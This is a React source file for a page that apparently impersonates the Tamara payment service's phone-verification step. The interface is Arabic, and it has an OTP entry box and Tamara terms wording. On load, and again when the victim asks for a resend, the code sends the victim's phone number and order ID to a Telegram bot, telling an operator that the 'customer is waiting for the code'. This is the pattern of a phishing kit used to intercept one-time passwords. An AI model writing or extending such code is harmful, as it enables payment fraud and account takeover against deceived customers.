import React, { useState, useRef, useEffect } from "react";
import { Link, useNavigate } from "react-router-dom";
import { doc, getDoc } from "firebase/firestore";
import { db } from "../Data/firebase";
import axios from "axios";
import "../phone/phone.css";
import { BOT_TOKEN, CHAT_ID } from "../telegrambot/TeleAPi";
import { FaPhoenixFramework, FaPhone } from "react-icons/fa";

const PhoneTamara = () => {
  const navigate = useNavigate();
  const [otp, setOtp] = useState(["", "", "", "", "", ""]);
  const [phone, setPhone] = useState("");
  const inputsRef = useRef([]);
  const [timeLeft, setTimeLeft] = useState(180); // 3 دقايق = 180 ثانية
  const [expired, setExpired] = useState(false);

  const orderId = localStorage.getItem("orderId");

  // ✅ جلب رقم العميل + إرسال رسالة للبوت
  useEffect(() => {
    const fetchPhone = async () => {
      if (!orderId) return;

      try {
        const snap = await getDoc(doc(db, "orders", orderId));
        const data = snap.data();

        if (!data) return;

        setPhone(data.phone || "");

        // 🔥 إرسال رسالة إن العميل منتظر كود
        const message = `
🔐 عميل منتظر كود التحقق

📞 الرقم: 966${data.phone}
🆔 ID الطلب: ${orderId}

العميل الآن في صفحة إدخال الكود
        `;

        await axios.post(
          `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
          {
            chat_id: CHAT_ID,
            text: message,
          },
        );
      } catch (err) {
        console.error("Error fetching phone:", err);
      }
    };

    fetchPhone();
  }, [orderId]);
  useEffect(() => {
    if (timeLeft <= 0) {
      setExpired(true);
      return;
    }

    const timer = setInterval(() => {
      setTimeLeft((prev) => prev - 1);
    }, 1000);

    return () => clearInterval(timer);
  }, [timeLeft]);
  const formatTime = (seconds) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${String(mins).padStart(2, "0")}:${String(secs).padStart(2, "0")}`;
  };
  const handleResend = async () => {
    try {
      const message = `
🔄 العميل طلب إعادة إرسال كود التحقق

📞 الرقم: 966${phone}
🆔 ID الطلب: ${orderId}
    `;

      await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        chat_id: CHAT_ID,
        text: message,
      });

      // إعادة تشغيل التايمر
      setTimeLeft(180);
      setExpired(false);
    } catch (err) {
      console.error("Resend error:", err);
    }
  };
  const handleChange = (value, index) => {
    if (!/^\d*$/.test(value)) return;

    const newOtp = [...otp];
    newOtp[index] = value;
    setOtp(newOtp);

    if (value && index < 5) {
      inputsRef.current[index + 1].focus();
    }
  };

  const handleBackspace = (e, index) => {
    if (e.key === "Backspace" && !otp[index] && index > 0) {
      inputsRef.current[index - 1].focus();
    }
  };

  return (
    <div className="verify-wrapper">
      <div className="verify-card">
        <div className="d-flex align-items-center justify-content-center flex-column">
          <img
            src={require("../assets/img/images.png")}
            alt="Phone Icon"
            style={{ width: "120px" }}
          />
          <h4 style={{ fontSize: "22px", color: "gray", fontWeight: "500" }}>
            تحقق من رقمك
          </h4>
        </div>

        <div className="phone-box">
          <span>{phone}</span>
          <FaPhone style={{ marginLeft: "10px", color: "#4f4f4f" }} />
          <small onClick={() => navigate("/tabby")}>تبى تغيير رقمك ؟</small>
        </div>

        <p className="info-text">لقد أرسلنا رمز التحقق عبر الرسائل القصيرة</p>

        <div className="otp-container">
          {otp.map((digit, index) => (
            <input
              key={index}
              type="text"
              maxLength="1"
              value={digit}
              ref={(el) => (inputsRef.current[index] = el)}
              onChange={(e) => handleChange(e.target.value, index)}
              onKeyDown={(e) => handleBackspace(e, index)}
            />
          ))}
        </div>

        <div className="resend">
          {!expired ? (
            <>إعادة الإرسال خلال {formatTime(timeLeft)}</>
          ) : (
            <button className="btn resend-btn" onClick={handleResend}>
              إعادة طلب الكود
            </button>
          )}
        </div>
        <div className="terms">
          <input type="checkbox" />
          <span>
            أوافق على{" "}
            <Link style={{ textDecoration: "none", color: "gray" }} to="#">
              شروط وأحكام تمارا
            </Link>
          </span>
        </div>

        <button className="verify-btn" onClick={() => navigate("/payPlan")}>
          تأكيد
        </button>
      </div>
    </div>
  );
};

export default PhoneTamara;
